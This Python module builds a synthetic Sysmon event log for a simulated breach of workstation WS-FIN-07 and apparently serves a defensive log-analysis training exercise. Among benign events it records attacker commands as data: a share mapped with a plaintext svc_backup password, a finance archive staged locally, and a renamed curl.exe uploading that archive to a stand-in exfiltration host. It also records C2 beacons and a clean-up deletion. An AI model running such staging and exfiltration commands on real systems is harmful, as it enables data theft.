"""WS-FIN-07, 18 November 2026, 08:41–10:15 UTC: the Sysmon slice used by module W7.

Sysmon has run on WS-FIN-07 since the pilot rollout (the log starts on 9 November). W1 used its first twelve events; this
slice keeps them and continues to 10:15. Sysmon answers the questions the earlier modules left open:

* what each process was (hashes, OriginalFileName, ParentCommandLine) and what it loaded (event 7): the 10:06:58
  PowerShell loaded the 1.0.0.0 System.Management.Automation of the 2.0 engine and made no connection;
* where processes connected (events 3 and 22): upd_sync.exe beacons to the C2 every 60 seconds over 443, the 10:07
  PowerShell fetched r.ps1 over port 80 and opened WinRM (5985) to SRV-FS-01, and SMB to the file server is made by the
  kernel ("System", PID 4), not by the program that asked for it;
* what happened after W6's window: at 10:10 the implant copies fin_q4.zip from Backup$ to C:\\Users\\Public\\Libraries
  as q4.bin, copies the built-in curl.exe there as msedgeupd.exe (OriginalFileName still curl.exe), uploads q4.bin to
  upload-cdn-sync.example (203.0.113.77, a new address) and at 10:14:50 deletes both files (event 26).

Benign activity around it: Excel opening a Finance workbook over SMB, the configuration manager inventory (SYSTEM),
a Defender signature update (event 13), Defender reading lsass with 0x1000 (event 10), Outlook talking to the mail
server, Windows Update. Synthetic only: the .example hosts and documentation addresses do not exist, and nothing here
describes how to run any tool.
"""
from __future__ import annotations

from dataclasses import replace

from app.training.labdata import cds_corp as corp
from app.training.tracks.items import EventSet
from app.training.tracks.windows.hostdata import (
    EXPLORER, FQDN, LOGON_KARIMOVA, OUTLOOK, POWERSHELL, SYSMON_OPERATIONAL, SYSTEM_ACCOUNT, WS_FIN_07, _SYSMON_EVENTS,
    sha256, sysmon_access, sysmon_delete, sysmon_dns, sysmon_file, sysmon_image, sysmon_network, sysmon_process,
    sysmon_registry, sysmon_terminate)
from app.training.tracks.windows.ws_fin_07_powershell import CCM_APP, CRADLE_APP, V2_APP
from app.training.tracks.windows.ws_fin_07_process import BACKUP_SHARE, IMPLANT_PID

_D = "2026-11-18T"
UPD = corp.PAYLOAD["path"]
UPD_CMD = f'"{UPD}" '
UPD_HASH = corp.PAYLOAD["sha256"].upper()
SYS32 = "C:\\Windows\\System32\\"
CMD = SYS32 + "cmd.exe"
CURL = SYS32 + "curl.exe"
CURL_HASH = sha256(CURL)
STAGE_DIR = "C:\\Users\\Public\\Libraries\\"
STAGED = STAGE_DIR + "q4.bin"
RENAMED = STAGE_DIR + "msedgeupd.exe"
EXFIL_DOMAIN = corp.EXFIL_DOMAIN
EXFIL_IP = corp.EXFIL_IP
EXFIL_URL = f"https://{EXFIL_DOMAIN}/u/7f3a"
FS_IP = corp.host("SRV-FS-01").ip
FS = "SRV-FS-01.cdslab.example"
EXCEL = r"C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE"
CCMEXEC = r"C:\Windows\CCM\CcmExec.exe"
MPCMDRUN = r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.24090.11-0\MpCmdRun.exe"
MSMPENG = r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.24090.11-0\MsMpEng.exe"
LSASS = SYS32 + "lsass.exe"
WUAUCLT = SYS32 + "wuauclt.exe"
SVCHOST = SYS32 + "svchost.exe"
KERNEL = "System"
SMA_V2 = r"C:\Windows\assembly\GAC_MSIL\System.Management.Automation\1.0.0.0__31bf3856ad364e35\System.Management.Automation.dll"
SMA_V5 = (r"C:\Windows\assembly\NativeImages_v4.0.30319_64\System.Manaa57fc8cc#\8c2b1f7e3d0a95c4e6b7a1d2f3c4b5a6"
          r"\System.Management.Automation.ni.dll")
V2_PID, PS_PID, CCM_PID = 8196, 8212, 7412
COPY_PID, CURLCOPY_PID, CURL_PID, DEL_PID = 8300, 8352, 8376, 8412

_WIN = dict(desc="Windows Command Processor", original="Cmd.Exe", version_text="10.0.22621.3672 (WinBuild.160101.0800)")
_PS = dict(desc="Windows PowerShell", original="PowerShell.EXE", version_text="10.0.22621.3880 (WinBuild.160101.0800)")
_SYS = dict(user=SYSTEM_ACCOUNT, logon_id="0x3E7", session="0", integrity="System", cwd="C:\\Windows\\system32\\\\")


def _cmd(rid, t, pid, command, cwd="C:\\Users\\a.karimova\\Documents\\\\"):
    return sysmon_process(rid, _D + t, image=CMD, pid=pid, cmd=f"C:\\Windows\\system32\\cmd.exe /c {command}", parent=UPD,
                          ppid=IMPLANT_PID, parent_cmd=UPD_CMD, cwd=cwd, **_WIN)


def _smb(rid, t, port):
    return sysmon_network(rid, t, image=KERNEL, pid=4, proto="tcp", src_port=port, dst_ip=FS_IP, dst_port=445,
                          dst_host=FS, user=SYSTEM_ACCOUNT)


def _beacons():
    """upd_sync.exe -> C2:443 every 60 s from 08:59 (W1 has 08:55–08:58) to 10:15, with a little jitter."""
    out = []
    for i in range(77):
        m = 59 + i
        t = f"{8 + m // 60:02d}:{m % 60:02d}:00.{(104 + 37 * i) % 300 + 100:03d}Z"
        out.append(("net", t, dict(image=UPD, pid=IMPLANT_PID, proto="tcp", src_port=50144 + i, dst_ip=corp.C2_IP,
                                   dst_port=443)))
    return out


_ROWS = [
    # 09:01 discovery (W5 saw the same commands in 4688)
    ("proc", "09:01:40.112Z", dict(cmd_=True, pid=6604, command="whoami /all")),
    ("raw", "09:01:40.153Z", lambda rid, t: sysmon_process(
        rid, t, image=SYS32 + "whoami.exe", pid=6620, cmd="whoami  /all", parent=CMD, ppid=6604,
        parent_cmd="C:\\Windows\\system32\\cmd.exe /c whoami /all", desc="whoami - displays logged on user information",
        original="whoami.exe", version_text="10.0.22621.1 (WinBuild.160101.0800)")),
    ("term", "09:01:40.532Z", dict(image=CMD, pid=6604)),
    # 09:03 Excel opens a Finance workbook from the file server: SMB is made by the kernel
    ("raw", "09:03:10.220Z", lambda rid, t: sysmon_process(
        rid, t, image=EXCEL, pid=6120, cmd=f'"{EXCEL}" "\\\\{FS}\\Finance\\Budget_2026.xlsx"', parent=EXPLORER, ppid=3896,
        parent_cmd=EXPLORER, desc="Microsoft Excel", product="Microsoft Office", original="Excel.exe",
        version_text="16.0.17928.20156")),
    ("raw", "09:03:10.611Z", lambda rid, t: _smb(rid, t, 50311)),
    # 09:08 configuration manager inventory (SYSTEM), PowerShell 5.1
    ("raw", "09:08:22.031Z", lambda rid, t: sysmon_process(
        rid, t, image=POWERSHELL, pid=CCM_PID, cmd=CCM_APP, parent=CCMEXEC, ppid=2840, parent_cmd=f'"{CCMEXEC}"',
        **_PS, **_SYS)),
    ("raw", "09:08:22.190Z", lambda rid, t: sysmon_image(
        rid, t, image=POWERSHELL, pid=CCM_PID, loaded=SMA_V5, version_text="10.0.22621.4391",
        desc="System.Management.Automation", original="System.Management.Automation.dll", user=SYSTEM_ACCOUNT)),
    ("term", "09:08:31.502Z", dict(image=POWERSHELL, pid=CCM_PID, user=SYSTEM_ACCOUNT)),
    # 09:30 Defender signature update
    ("raw", "09:30:02.461Z", lambda rid, t: sysmon_process(
        rid, t, image=MPCMDRUN, pid=7612, cmd=f'"{MPCMDRUN}" SignaturesUpdateService -ScheduleJob -UnmanagedUpdate',
        parent=SVCHOST, ppid=1288, parent_cmd="C:\\Windows\\system32\\svchost.exe -k netsvcs -p -s Schedule",
        desc="Microsoft Malware Protection Command Line Utility", product="Microsoft® Windows® Operating System",
        original="MpCmdRun.exe", version_text="4.18.24090.11 (WinBuild.160101.0800)", **_SYS)),
    ("raw", "09:30:17.208Z", lambda rid, t: sysmon_registry(
        rid, t, image=MPCMDRUN, pid=7612,
        key="HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Signature Updates\\AVSignatureVersion", details="1.421.512.0")),
    ("term", "09:30:19.840Z", dict(image=MPCMDRUN, pid=7612, user=SYSTEM_ACCOUNT)),
    # 09:41 Defender reads lsass with a query-only right
    ("raw", "09:41:07.518Z", lambda rid, t: sysmon_access(
        rid, t, source=MSMPENG, spid=3412, stid=6120, target=LSASS, tpid=812, access="0x1000",
        trace="C:\\Windows\\SYSTEM32\\ntdll.dll+a0d84|C:\\Windows\\System32\\KERNELBASE.dll+5fdbe|"
              "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.24090.11-0\\mpengine.dll+2f1a5c",
        source_user=SYSTEM_ACCOUNT, target_user=SYSTEM_ACCOUNT)),
    # 09:47 Outlook syncs mail with the internal mail server
    ("raw", "09:47:12.004Z", lambda rid, t: sysmon_dns(rid, t, image=OUTLOOK, pid=4410, query="mail.cdslab.example",
                                                        result=corp.host("EXCH-01").ip)),
    ("net", "09:47:12.031Z", dict(image=OUTLOOK, pid=4410, proto="tcp", src_port=50402, dst_ip=corp.host("EXCH-01").ip,
                                  dst_port=443, dst_host="EXCH-01.cdslab.example")),
    # 10:00 Windows Update
    ("raw", "10:00:00.512Z", lambda rid, t: sysmon_process(
        rid, t, image=WUAUCLT, pid=8040, cmd=f'"{WUAUCLT}" /RunHandlerComServer', parent=SVCHOST, ppid=1124,
        parent_cmd="C:\\Windows\\system32\\svchost.exe -k netsvcs -p -s wuauserv", desc="Windows Update",
        original="wuauclt.exe", version_text="10.0.22621.4387 (WinBuild.160101.0800)", **_SYS)),
    # 10:04 net use with svc_backup (W5) and the SMB session it opens
    ("proc", "10:04:11.830Z", dict(cmd_=True, pid=8104,
                                   command=f"net use {BACKUP_SHARE} /user:CDSLAB\\svc_backup Backup@2019")),
    ("raw", "10:04:11.871Z", lambda rid, t: sysmon_process(
        rid, t, image=SYS32 + "net.exe", pid=8120, cmd=f"net  use {BACKUP_SHARE} /user:CDSLAB\\svc_backup Backup@2019",
        parent=CMD, ppid=8104, parent_cmd=f"C:\\Windows\\system32\\cmd.exe /c net use {BACKUP_SHARE} "
                                         "/user:CDSLAB\\svc_backup Backup@2019",
        desc="Net Command", original="net.exe", version_text="10.0.22621.1 (WinBuild.160101.0800)")),
    ("raw", "10:04:11.902Z", lambda rid, t: _smb(rid, t, 50733)),
    ("term", "10:04:14.230Z", dict(image=CMD, pid=8104)),
    # 10:06:58 PowerShell 2.0: the old engine is loaded, no network
    ("raw", "10:06:58.402Z", lambda rid, t: sysmon_process(rid, t, image=POWERSHELL, pid=V2_PID, cmd=V2_APP, parent=UPD,
                                                            ppid=IMPLANT_PID, parent_cmd=UPD_CMD, **_PS)),
    ("raw", "10:06:58.437Z", lambda rid, t: sysmon_image(
        rid, t, image=POWERSHELL, pid=V2_PID, loaded=SMA_V2, version_text="6.1.7600.16385",
        desc="System.Management.Automation", original="System.Management.Automation.dll")),
    ("term", "10:06:59.017Z", dict(image=POWERSHELL, pid=V2_PID)),
    # 10:07:05 PowerShell 5.1: r.ps1 over port 80, WinRM to SRV-FS-01
    ("raw", "10:07:05.090Z", lambda rid, t: sysmon_process(rid, t, image=POWERSHELL, pid=PS_PID, cmd=CRADLE_APP, parent=UPD,
                                                            ppid=IMPLANT_PID, parent_cmd=UPD_CMD, **_PS)),
    ("raw", "10:07:05.141Z", lambda rid, t: sysmon_image(
        rid, t, image=POWERSHELL, pid=PS_PID, loaded=SMA_V5, version_text="10.0.22621.4391",
        desc="System.Management.Automation", original="System.Management.Automation.dll")),
    ("raw", "10:07:05.548Z", lambda rid, t: sysmon_dns(rid, t, image=POWERSHELL, pid=PS_PID, query=corp.C2_DOMAIN,
                                                        result=corp.C2_IP)),
    ("net", "10:07:05.571Z", dict(image=POWERSHELL, pid=PS_PID, proto="tcp", src_port=50761, dst_ip=corp.C2_IP, dst_port=80,
                                  dst_host=corp.C2_DOMAIN)),
    ("net", "10:07:06.409Z", dict(image=POWERSHELL, pid=PS_PID, proto="tcp", src_port=50762, dst_ip=FS_IP, dst_port=5985,
                                  dst_host=FS)),
    ("term", "10:09:41.300Z", dict(image=POWERSHELL, pid=PS_PID)),
    # 10:10 the archive is copied from Backup$ to the workstation under another name
    ("proc", "10:10:20.505Z", dict(cmd_=True, pid=COPY_PID, command=f"copy {BACKUP_SHARE}\\fin_q4.zip {STAGED}")),
    ("raw", "10:10:20.588Z", lambda rid, t: _smb(rid, t, 50790)),
    ("raw", "10:10:20.702Z", lambda rid, t: sysmon_file(rid, t, image=CMD, pid=COPY_PID, target=STAGED)),
    ("term", "10:10:26.914Z", dict(image=CMD, pid=COPY_PID)),
    # 10:11:40 the built-in curl.exe is copied under a browser-like name
    ("proc", "10:11:40.212Z", dict(cmd_=True, pid=CURLCOPY_PID, command=f"copy {CURL} {RENAMED}")),
    ("raw", "10:11:40.301Z", lambda rid, t: sysmon_file(rid, t, image=CMD, pid=CURLCOPY_PID, target=RENAMED)),
    ("term", "10:11:40.402Z", dict(image=CMD, pid=CURLCOPY_PID)),
    # 10:11:52 upload to a new host
    ("raw", "10:11:52.118Z", lambda rid, t: sysmon_process(
        rid, t, image=RENAMED, pid=CURL_PID, cmd=f'"{RENAMED}" -s -T {STAGED} {EXFIL_URL}', parent=UPD, ppid=IMPLANT_PID,
        parent_cmd=UPD_CMD, desc="The curl executable", product="The curl executable", company="curl",
        original="curl.exe", version_text="8.9.1.0", hashes=CURL_HASH, cwd=STAGE_DIR + "\\")),
    ("raw", "10:11:52.305Z", lambda rid, t: sysmon_dns(rid, t, image=RENAMED, pid=CURL_PID, query=EXFIL_DOMAIN,
                                                        result=EXFIL_IP)),
    ("net", "10:11:52.342Z", dict(image=RENAMED, pid=CURL_PID, proto="tcp", src_port=50803, dst_ip=EXFIL_IP, dst_port=443,
                                  dst_host=EXFIL_DOMAIN)),
    ("term", "10:14:47.906Z", dict(image=RENAMED, pid=CURL_PID)),
    # 10:14:50 clean-up
    ("proc", "10:14:50.214Z", dict(cmd_=True, pid=DEL_PID, command=f"del /f /q {STAGED} {RENAMED}")),
    ("raw", "10:14:50.297Z", lambda rid, t: sysmon_delete(rid, t, image=CMD, pid=DEL_PID, target=STAGED,
                                                           hashes=sha256("fin_q4.zip"), executable=False)),
    ("raw", "10:14:50.311Z", lambda rid, t: sysmon_delete(rid, t, image=CMD, pid=DEL_PID, target=RENAMED,
                                                           hashes=CURL_HASH, executable=True)),
    ("term", "10:14:50.420Z", dict(image=CMD, pid=DEL_PID)),
] + _beacons()

_FIRST_RID = 7781


def _build():
    rows = sorted(_ROWS, key=lambda r: r[1])
    out = []
    for i, (kind, t, spec) in enumerate(rows):
        rid, ts = _FIRST_RID + i, _D + t if not t.startswith(_D) else t
        if kind == "raw":
            out.append(spec(rid, ts))
        elif kind == "net":
            out.append(sysmon_network(rid, ts, **spec))
        elif kind == "term":
            out.append(sysmon_terminate(rid, ts, **spec))
        else:
            out.append(_cmd(rid, t, spec["pid"], spec["command"]))
    return tuple(out)


_EVENTS = _build()
_LOGS = tuple(replace(g, records=61320 + 12 + len(_EVENTS), size_kb=31744) if g.name == SYSMON_OPERATIONAL else g
              for g in WS_FIN_07.logs)

WS_FIN_07_SYSMON = EventSet(
    computer=FQDN, utc_offset=WS_FIN_07.utc_offset, tz_name=WS_FIN_07.tz_name, logs=_LOGS,
    events=tuple(sorted(_SYSMON_EVENTS + _EVENTS, key=lambda e: e.time)),
    note="WS-FIN-07, 18.11.2026, 08:41–10:15 UTC. Simulyator yalnız Microsoft-Windows-Sysmon/Operational logunu göstərir "
         "(event 1, 3, 5, 7, 10, 11, 13, 22, 26). Sysmon konfiqurasiyası conhost.exe və image load-ların çoxunu filtrləyir.",
)

__all__ = ["WS_FIN_07_SYSMON", "EXFIL_DOMAIN", "EXFIL_IP", "STAGED", "RENAMED", "CURL", "UPD_HASH", "LOGON_KARIMOVA"]
